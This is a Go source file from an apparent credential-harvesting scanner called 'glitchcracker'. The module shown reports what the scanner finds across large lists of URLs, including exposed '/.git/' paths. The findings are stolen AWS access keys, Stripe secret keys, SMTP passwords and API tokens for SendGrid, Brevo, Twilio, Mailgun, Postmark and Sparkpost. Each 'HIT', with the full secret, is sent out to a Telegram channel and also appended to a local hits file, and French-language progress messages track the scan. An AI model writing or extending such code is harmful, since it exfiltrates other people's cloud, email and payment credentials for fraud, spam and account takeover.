package telegram

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"

	"glitchcracker/models"
)


type Service struct {
	botToken          string
	statsChannelID    string
	validHitsChannelID   string
	invalidHitsChannelID string
	client            *http.Client
	mu                sync.Mutex
	sentUrls          map[string]bool
	dataDir           string
	validHitsFile     string
	invalidHitsFile   string
	hitCounterFile    string
	currentStats      *models.ScanStatistics
	statsMessageID    int
	statsChatID       string
	statsTimer        *time.Ticker
	statsTimerDone    chan bool
	lastSentStatsText string // prevents "message is not modified" errors
	logMu             sync.Mutex
	counterMu         sync.Mutex
}

func New(botToken, statsChannelID, validHitsChannelID, invalidHitsChannelID string) *Service {
	dataDir := filepath.Join(".", "data")
	os.MkdirAll(dataDir, 0755)
	s := &Service{
		botToken:             botToken,
		statsChannelID:       statsChannelID,
		validHitsChannelID:   validHitsChannelID,
		invalidHitsChannelID: invalidHitsChannelID,
		client:               &http.Client{Timeout: 15 * time.Second},
		sentUrls:             make(map[string]bool),
		dataDir:              dataDir,
		validHitsFile:        filepath.Join(dataDir, "hits-valid.json"),
		invalidHitsFile:      filepath.Join(dataDir, "hits-invalid.json"),
		hitCounterFile:       filepath.Join(dataDir, "hit-counter.json"),
		statsTimerDone:       make(chan bool),
	}
	s.initHitsFiles()
	s.initHitCounter()
	return s
}

func (s *Service) Close() {
	if s.statsTimer != nil {
		s.statsTimer.Stop()
	}
}

// ─── Telegram API calls ────────────────────────────────────────────────────

func (s *Service) apiURL(method string) string {
	return fmt.Sprintf("https://api.telegram.org/bot%s/%s", s.botToken, method)
}

func (s *Service) sendRequest(method string, body map[string]interface{}) (int, error) {
	// Detection-only / safe mode guard: if BotToken is missing, do not call Telegram.
	if s.botToken == "" {
		return 0, fmt.Errorf("telegram bot token missing")
	}
	data, _ := json.Marshal(body)
	resp, err := s.client.Post(s.apiURL(method), "application/json", bytes.NewReader(data))
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()
	var result struct {
		OK     bool `json:"ok"`
		Result struct {
			MessageID int `json:"message_id"`
		} `json:"result"`
	}
	b, _ := io.ReadAll(resp.Body)
	json.Unmarshal(b, &result)
	if !result.OK {
		return 0, fmt.Errorf("telegram error: %s", string(b))
	}
	return result.Result.MessageID, nil
}

func (s *Service) SendTextMessage(chatID, text string) (int, error) {
	return s.sendRequest("sendMessage", map[string]interface{}{
		"chat_id":    chatID,
		"text":       text,
		"parse_mode": "Markdown",
	})
}

func (s *Service) EditMessage(chatID string, messageID int, text string) error {
	_, err := s.sendRequest("editMessageText", map[string]interface{}{
		"chat_id":    chatID,
		"message_id": messageID,
		"text":       text,
		"parse_mode": "Markdown",
	})
	return err
}

func (s *Service) DeleteMessage(chatID string, messageID int) error {
	_, err := s.sendRequest("deleteMessage", map[string]interface{}{
		"chat_id":    chatID,
		"message_id": messageID,
	})
	return err
}

// ─── Public methods ────────────────────────────────────────────────────────

func (s *Service) StartScan(fileName string, totalUrls int) {
	s.currentStats = &models.ScanStatistics{
		CurrentFileName: fileName,
		ProcessedUrls:   0,
		RemainingUrls:   totalUrls,
		StartTime:       time.Now(),
	}
	s.startStatsTimer()
}

func (s *Service) StartScanAsync(fileName string, totalUrls int) error {
	s.currentStats = &models.ScanStatistics{
		CurrentFileName: fileName,
		ProcessedUrls:   0,
		RemainingUrls:   totalUrls,
		StartTime:       time.Now(),
	}
	err := s.sendInitialScanMessage(fileName, totalUrls)
	s.startStatsTimer()
	return err
}

func (s *Service) UpdateScanProgress(processed, remaining int) {
	if s.currentStats == nil {
		return
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	s.currentStats.ProcessedUrls = processed
	s.currentStats.RemainingUrls = remaining
	s.currentStats.ElapsedTime = time.Since(s.currentStats.StartTime)
}

func (s *Service) UpdateScanHits(aws, sendgrid, brevo, smtp, twilio, mailgun, postmark, sparkpost, stripe int) {
	if s.currentStats == nil {
		return
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	s.currentStats.AwsHits = aws
	s.currentStats.SendGridHits = sendgrid
	s.currentStats.BrevoHits = brevo
	s.currentStats.SmtpHits = smtp
	s.currentStats.TwilioHits = twilio
	s.currentStats.MailgunHits = mailgun
	s.currentStats.PostmarkHits = postmark
	s.currentStats.SparkpostHits = sparkpost
	s.currentStats.StripeHits = stripe
	s.currentStats.TotalHits = aws + sendgrid + brevo + smtp + twilio + mailgun + postmark + sparkpost + stripe
}

func (s *Service) UpdateScanStatistics(stats *models.ScanStatistics) *models.ScanStatistics {
	if stats == nil {
		return &models.ScanStatistics{}
	}
	stats.ElapsedTime = time.Since(stats.StartTime)
	return stats
}

func (s *Service) EndScan() {
	s.stopStatsTimer()
	if s.statsMessageID != 0 && s.statsChatID != "" {
		s.DeleteMessage(s.statsChatID, s.statsMessageID)
		s.statsMessageID = 0
		s.statsChatID = ""
	}
	s.currentStats = nil
}

func (s *Service) SendFinalScanStats() error {
	if s.currentStats == nil {
		return nil
	}
	msg := s.buildFinalStatsMessage()
	if s.statsMessageID != 0 && s.statsChatID != "" {
		s.DeleteMessage(s.statsChatID, s.statsMessageID)
		s.statsMessageID = 0
		s.statsChatID = ""
	}
	_, err := s.SendTextMessage(s.statsChannelID, msg)
	return err
}

// ─── Hit sending ───────────────────────────────────────────────────────────

// SendHitsAsync only updates stats — Telegram notifications are handled by validator package
func (s *Service) SendHitsAsync(result *models.ScrapingResult) error {
	s.updateScanStatisticsFromResult(result)
	s.saveHitText(result)
	return nil
}

func (s *Service) SendAwsHitsAsync(hits []*models.ScrapingResult) error {
	for _, h := range hits {
		if h.AKIA != "" && h.SecretKey != "" {
			s.SendHitsAsync(h)
		}
	}
	return nil
}

func (s *Service) buildHitKey(r *models.ScrapingResult) string {
	if strings.HasPrefix(r.Path, "/.git/") {
		return fmt.Sprintf("%s|%s|%s|%s|%s|%s|%s", r.Url, r.Path, r.AKIA, r.SecretKey, r.Region, r.SendGridApiKey, r.BrevoApiKey)
	}
	return fmt.Sprintf("%s|%s|%s|%s|%s|%s", r.Url, r.AKIA, r.SecretKey, r.Region, r.SendGridApiKey, r.BrevoApiKey)
}

// ─── Hit message builders ──────────────────────────────────────────────────

func (s *Service) sendAwsHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	region := r.Region
	if region == "" {
		region = "us-east-1"
	}
	msg := fmt.Sprintf("🔑 *AWS HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🔑 *AKIA:* `%s`\n"+
		"🗝️ *Secret:* `%s`\n"+
		"🌍 *Region:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path, r.AKIA, r.SecretKey, region,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendSendGridHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	quota := r.SendGridQuota
	if quota == "" {
		quota = "N/A"
	}
	msg := fmt.Sprintf("📧 *SENDGRID HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🔑 *API Key:* `%s`\n"+
		"📊 *Quota:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path, r.SendGridApiKey, quota,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendBrevoHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	msg := fmt.Sprintf("🔵 *BREVO HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🔑 *API Key:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path, r.BrevoApiKey,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendSmtpHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	msg := fmt.Sprintf("📬 *SMTP HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🖥️ *Host:* `%s`\n"+
		"👤 *User:* `%s`\n"+
		"🔑 *Pass:* `%s`\n"+
		"📨 *From:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path,
		r.SmtpMailHost, r.SmtpMailUsername, r.SmtpMailPassword, r.SmtpMailFrom,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendTwilioHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	msg := fmt.Sprintf("📞 *TWILIO HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🆔 *Account SID:* `%s`\n"+
		"🔑 *Auth Token:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path, r.TwilioAccountSid, r.TwilioAuthToken,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendMailgunHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	domain := r.MailgunDomain
	if domain == "" {
		domain = "N/A"
	}
	msg := fmt.Sprintf("🔫 *MAILGUN HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🔑 *API Key:* `%s`\n"+
		"🌐 *Domain:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path, r.MailgunApiKey, domain,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendPostmarkHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	msg := fmt.Sprintf("📮 *POSTMARK HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🔑 *API Key:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path, r.PostmarkApiKey,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendSparkpostHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	msg := fmt.Sprintf("⚡ *SPARKPOST HIT #%d*\n\n"+
		"🌐 *URL:* `%s`\n"+
		"📁 *Path:* `%s`\n\n"+
		"🔑 *API Key:* `%s`\n\n"+
		"⏰ *Découvert:* `%s`",
		hitNum, r.Url, r.Path, r.SparkpostApiKey,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

func (s *Service) sendStripeHit(r *models.ScrapingResult) error {
	hitNum := s.getNextHitNumber()
	pub := r.StripePublishableKey
	if pub == "" {
		pub = "N/A"
	}
	msg := fmt.Sprintf("⚜️ *Gaúcho* ⚜️\n"+
		"━━━━━━━━━━━━━━━━━\n"+
		"💎 *HIT #%d │ STRIPE* 💎\n\n"+
		"🔗 *URL:* `%s`\n"+
		"📂 *Path:* `%s`\n\n"+
		"🔐 *Secret Key:* `%s`\n"+
		"🔑 *Pub Key:* `%s`\n\n"+
		"⏱️ *Détecté:* `%s`",
		hitNum, r.Url, r.Path, r.StripeSecretKey, pub,
		time.Now().Format("2006-01-02 15:04:05"))

	_, err := s.SendTextMessage(s.validHitsChannelID, msg)
	if err == nil {
		s.saveHitText(r)
	}
	return err
}

// ─── Scan stats message ────────────────────────────────────────────────────

func (s *Service) sendInitialScanMessage(fileName string, totalUrls int) error {
	msg := fmt.Sprintf("⚜️ *Gaúcho* ⚜️\n"+
		"━━━━━━━━━━━━━━━━━\n"+
		"🏁 *DÉBUT DU SCAN* 🏁\n\n"+
		"📋 *Fichier:* `%s`\n"+
		"🔢 *Total URLs:* `%d`\n\n"+
		"🔄 _Initialisation en cours..._\n"+
		"⚡ _Mise à jour automatique_\n\n"+
		"🎯 *HITS:* `0`\n"+
		"📈 _En attente de détection..._\n\n"+
		"⏱️ *Début:* `%s`",
		fileName, totalUrls,
		time.Now().Format("2006-01-02 15:04:05"))

	msgID, err := s.SendTextMessage(s.statsChannelID, msg)
	if err == nil {
		s.statsMessageID = msgID
		s.statsChatID = s.statsChannelID
	}
	return err
}

func (s *Service) buildScanStatsMessage(stats *models.ScanStatistics) string {
	total := stats.ProcessedUrls + stats.RemainingUrls
	var pct float64
	if total > 0 {
		pct = float64(stats.ProcessedUrls) * 100.0 / float64(total)
	}
	bar := progressBar(pct, 20)
	var etaStr string
	if stats.ProcessedUrls > 0 && stats.RemainingUrls > 0 {
		secs := stats.ElapsedTime.Seconds() / float64(stats.ProcessedUrls) * float64(stats.RemainingUrls)
		d := time.Duration(secs) * time.Second
		etaStr = fmt.Sprintf("%02d:%02d:%02d", int(d.Hours()), int(d.Minutes())%60, int(d.Seconds())%60)
	} else {
		etaStr = "N/A"
	}
	cpm := 0.0
	if stats.ElapsedTime.Minutes() > 0 {
		cpm = float64(stats.ProcessedUrls) / stats.ElapsedTime.Minutes()
	}

	var sb strings.Builder
	sb.WriteString("⚜️ *Gaúcho* ⚜️\n")
	sb.WriteString("━━━━━━━━━━━━━━━━━\n")
	sb.WriteString("🏴 *SCAN EN COURS* 🏴\n\n")
	fmt.Fprintf(&sb, "📋 _Fichier:_ `%s`\n\n", stats.CurrentFileName)
	sb.WriteString("📊 *PROGRESSION*\n")
	fmt.Fprintf(&sb, "🔢 _Traitées:_ `%d`\n", stats.ProcessedUrls)
	fmt.Fprintf(&sb, "⏳ _Restantes:_ `%d`\n", stats.RemainingUrls)
	fmt.Fprintf(&sb, "📈 _Avancement:_ `%.1f%%`\n", pct)
	fmt.Fprintf(&sb, "%s `%.1f%%`\n\n", bar, pct)
	sb.WriteString("⏱️ *PERFORMANCE*\n")
	fmt.Fprintf(&sb, "🕐 _Temps:_ `%s`\n", formatDuration(stats.ElapsedTime))
	fmt.Fprintf(&sb, "🎯 _ETA:_ `%s`\n", etaStr)
	fmt.Fprintf(&sb, "⚡ _CPM:_ `%.0f`\n\n", cpm)
	sb.WriteString("🎯 *HITS DÉTECTÉS*\n")
	fmt.Fprintf(&sb, "💠 *Total:* `%d` _(sans doublons)_\n\n", stats.TotalHits)
	type hitLine struct{ name string; count int; emoji string }
	lines := []hitLine{
		{"AWS", stats.AwsHits, "☁️"},
		{"SendGrid", stats.SendGridHits, "💌"},
		{"Brevo", stats.BrevoHits, "📨"},
		{"SMTP", stats.SmtpHits, "✉️"},
		{"Twilio", stats.TwilioHits, "📱"},
		{"Mailgun", stats.MailgunHits, "📧"},
		{"Postmark", stats.PostmarkHits, "📩"},
		{"Sparkpost", stats.SparkpostHits, "⚡"},
		{"Stripe", stats.StripeHits, "💎"},
	}
	hasHits := false
	for _, l := range lines {
		if l.count > 0 {
			hasHits = true
			break
		}
	}
	if hasHits {
		sb.WriteString("📊 *RÉPARTITION:*\n")
		for _, l := range lines {
			if l.count > 0 {
				fmt.Fprintf(&sb, "%s *%s:* `%d`\n", l.emoji, l.name, l.count)
			}
		}
	} else {
		sb.WriteString("🔍 _Aucun hit pour le moment..._\n")
	}
	fmt.Fprintf(&sb, "\n⏱️ _Mise à jour:_ `%s`", time.Now().Format("15:04:05"))
	return sb.String()
}

func (s *Service) buildFinalStatsMessage() string {
	if s.currentStats == nil {
		return "Scan terminé."
	}
	stats := s.currentStats
	var sb strings.Builder
	sb.WriteString("⚜️ *Gaúcho* ⚜️\n")
	sb.WriteString("━━━━━━━━━━━━━━━━━\n")
	sb.WriteString("🏆 *SCAN TERMINÉ* 🏆\n\n")
	fmt.Fprintf(&sb, "📋 *Fichier:* `%s`\n", stats.CurrentFileName)
	fmt.Fprintf(&sb, "🔢 *URLs totales:* `%d`\n\n", stats.ProcessedUrls+stats.RemainingUrls)
	sb.WriteString("⏱️ *RÉSULTATS FINAUX*\n")
	fmt.Fprintf(&sb, "🕐 _Durée totale:_ `%s`\n\n", formatDuration(stats.ElapsedTime))
	sb.WriteString("🎯 *HITS FINAUX*\n")
	fmt.Fprintf(&sb, "💠 *Total:* `%d` _(sans doublons)_\n\n", stats.TotalHits)
	fmt.Fprintf(&sb, "⏱️ *Fin:* `%s`", time.Now().Format("2006-01-02 15:04:05"))
	return sb.String()
}

func (s *Service) sendScanStatisticsUpdate() {
	if s.currentStats == nil {
		return
	}
	s.currentStats = s.UpdateScanStatistics(s.currentStats)
	msg := s.buildScanStatsMessage(s.currentStats)

	// Skip edit if message hasn't changed (prevents Telegram "message is not modified" error)
	s.mu.Lock()
	if msg == s.lastSentStatsText {
		s.mu.Unlock()
		return
	}
	s.lastSentStatsText = msg
	s.mu.Unlock()

	if s.statsMessageID != 0 && s.statsChatID != "" {
		err := s.EditMessage(s.statsChatID, s.statsMessageID, msg)
		if err != nil {
			// Log the error but DON'T delete the message.
			// Telegram returns errors for "message is not modified" and transient issues.
			// Deleting + resending causes message loss and spam.
			s.logError(fmt.Sprintf("EditMessage failed (will retry next tick): %v", err))
		}
	} else {
		// No message yet — send the first one
		id, err := s.SendTextMessage(s.statsChannelID, msg)
		if err == nil {
			s.statsMessageID = id
			s.statsChatID = s.statsChannelID
		} else {
			s.logError(fmt.Sprintf("SendTextMessage stats failed: %v", err))
		}
	}
}

func (s *Service) startStatsTimer() {
	if s.statsTimer != nil {
		s.statsTimer.Stop()
	}

	// Send the first stats message immediately (don't wait 30s)
	s.sendScanStatisticsUpdate()

	interval := time.Duration(30000+rand.Intn(15000)) * time.Millisecond
	s.statsTimer = time.NewTicker(interval)
	go func() {
		for {
			select {
			case <-s.statsTimer.C:
				s.sendScanStatisticsUpdate()
				// randomize next interval
				s.statsTimer.Reset(time.Duration(30000+rand.Intn(15000)) * time.Millisecond)
			case <-s.statsTimerDone:
				return
			}
		}
	}()
}


func (s *Service) stopStatsTimer() {
	if s.statsTimer != nil {
		s.statsTimer.Stop()
		s.statsTimer = nil
	}
	select {
	case s.statsTimerDone <- true:
	default:
	}
}

func (s *Service) updateScanStatisticsFromResult(r *models.ScrapingResult) {
	if s.currentStats == nil {
		return
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	if r.AKIA != "" && r.SecretKey != "" {
		s.currentStats.AwsHits++
	}
	if r.SendGridApiKey != "" {
		s.currentStats.SendGridHits++
	}
	if r.BrevoApiKey != "" {
		s.currentStats.BrevoHits++
	}
	if r.SmtpMailHost != "" {
		s.currentStats.SmtpHits++
	}
	if r.TwilioAccountSid != "" {
		s.currentStats.TwilioHits++
	}
	if r.MailgunApiKey != "" {
		s.currentStats.MailgunHits++
	}
	if r.PostmarkApiKey != "" {
		s.currentStats.PostmarkHits++
	}
	if r.SparkpostApiKey != "" {
		s.currentStats.SparkpostHits++
	}
	if r.StripeSecretKey != "" {
		s.currentStats.StripeHits++
	}
	s.currentStats.TotalHits = s.currentStats.AwsHits + s.currentStats.SendGridHits +
		s.currentStats.BrevoHits + s.currentStats.SmtpHits + s.currentStats.TwilioHits +
		s.currentStats.MailgunHits + s.currentStats.PostmarkHits + s.currentStats.SparkpostHits +
		s.currentStats.StripeHits
}

// ─── Hit text file saving ──────────────────────────────────────────────────

func (s *Service) saveHitText(r *models.ScrapingResult) {
	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("[%s] URL: %s | Path: %s\n", time.Now().Format("2006-01-02 15:04:05"), r.Url, r.Path))
	if r.AKIA != "" {
		sb.WriteString(fmt.Sprintf("  AWS: AKIA=%s | Secret=%s | Region=%s\n", r.AKIA, r.SecretKey, r.Region))
	}
	if r.SendGridApiKey != "" {
		sb.WriteString("  SendGrid: " + r.SendGridApiKey + "\n")
	}
	if r.BrevoApiKey != "" {
		sb.WriteString("  Brevo: " + r.BrevoApiKey + "\n")
	}
	if r.SmtpMailHost != "" {
		sb.WriteString(fmt.Sprintf("  SMTP: host=%s user=%s pass=%s\n", r.SmtpMailHost, r.SmtpMailUsername, r.SmtpMailPassword))
	}
	if r.TwilioAccountSid != "" {
		sb.WriteString(fmt.Sprintf("  Twilio: SID=%s Token=%s\n", r.TwilioAccountSid, r.TwilioAuthToken))
	}
	if r.MailgunApiKey != "" {
		sb.WriteString(fmt.Sprintf("  Mailgun: key=%s domain=%s\n", r.MailgunApiKey, r.MailgunDomain))
	}
	if r.PostmarkApiKey != "" {
		sb.WriteString("  Postmark: " + r.PostmarkApiKey + "\n")
	}
	if r.SparkpostApiKey != "" {
		sb.WriteString("  Sparkpost: " + r.SparkpostApiKey + "\n")
	}
	if r.StripeSecretKey != "" {
		sb.WriteString(fmt.Sprintf("  Stripe: sk=%s pk=%s\n", r.StripeSecretKey, r.StripePublishableKey))
	}
	f, err := os.OpenFile("hits.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	f.WriteString(sb.String())
}

// ─── Hit counter ───────────────────────────────────────────────────────────

func (s *Service) initHitCounter() {
	if _, err := os.Stat(s.hitCounterFile); os.IsNotExist(err) {
		data := map[string]interface{}{"globalHitNumber": 0, "lastUpdate": time.Now().Format(time.RFC3339)}
		b, _ := json.MarshalIndent(data, "", "  ")
		os.WriteFile(s.hitCounterFile, b, 0644)
	}
}

func (s *Service) getNextHitNumber() int {
	s.counterMu.Lock()
	defer s.counterMu.Unlock()
	data, err := os.ReadFile(s.hitCounterFile)
	if err != nil {
		return 0
	}
	var m map[string]interface{}
	json.Unmarshal(data, &m)
	num := 0
	if v, ok := m["globalHitNumber"]; ok {
		if f, ok := v.(float64); ok {
			num = int(f)
		}
	}
	num++
	m["globalHitNumber"] = num
	m["lastUpdate"] = time.Now().Format(time.RFC3339)
	b, _ := json.MarshalIndent(m, "", "  ")
	os.WriteFile(s.hitCounterFile, b, 0644)
	return num
}

// ─── Hits files ────────────────────────────────────────────────────────────

func (s *Service) initHitsFiles() {
	for _, f := range []string{s.validHitsFile, s.invalidHitsFile} {
		if _, err := os.Stat(f); os.IsNotExist(err) {
			data := map[string]interface{}{
				"hits":        []interface{}{},
				"lastUpdate":  time.Now().Format(time.RFC3339),
				"totalCount":  0,
			}
			b, _ := json.MarshalIndent(data, "", "  ")
			os.WriteFile(f, b, 0644)
		}
	}
}

// ─── Logging ───────────────────────────────────────────────────────────────

func (s *Service) logError(msg string) {
	s.logMu.Lock()
	defer s.logMu.Unlock()
	f, err := os.OpenFile("error_log.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "%s: %s\n", time.Now().Format(time.RFC3339), msg)
}

func (s *Service) logTelegram(msg string) {
	s.logMu.Lock()
	defer s.logMu.Unlock()
	f, err := os.OpenFile("telegram_log.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "%s: %s\n", time.Now().Format(time.RFC3339), msg)
}

// ─── Helpers ───────────────────────────────────────────────────────────────

func progressBar(pct float64, length int) string {
	filled := int(pct / 100.0 * float64(length))
	if filled < 0 {
		filled = 0
	}
	if filled > length {
		filled = length
	}
	empty := length - filled
	bar := strings.Repeat("█", filled) + strings.Repeat("░", empty)
	return fmt.Sprintf("`%s` `%.1f%%`", bar, pct)
}

func formatDuration(d time.Duration) string {
	h := int(d.Hours())
	m := int(d.Minutes()) % 60
	sec := int(d.Seconds()) % 60
	return fmt.Sprintf("%02d:%02d:%02d", h, m, sec)
}
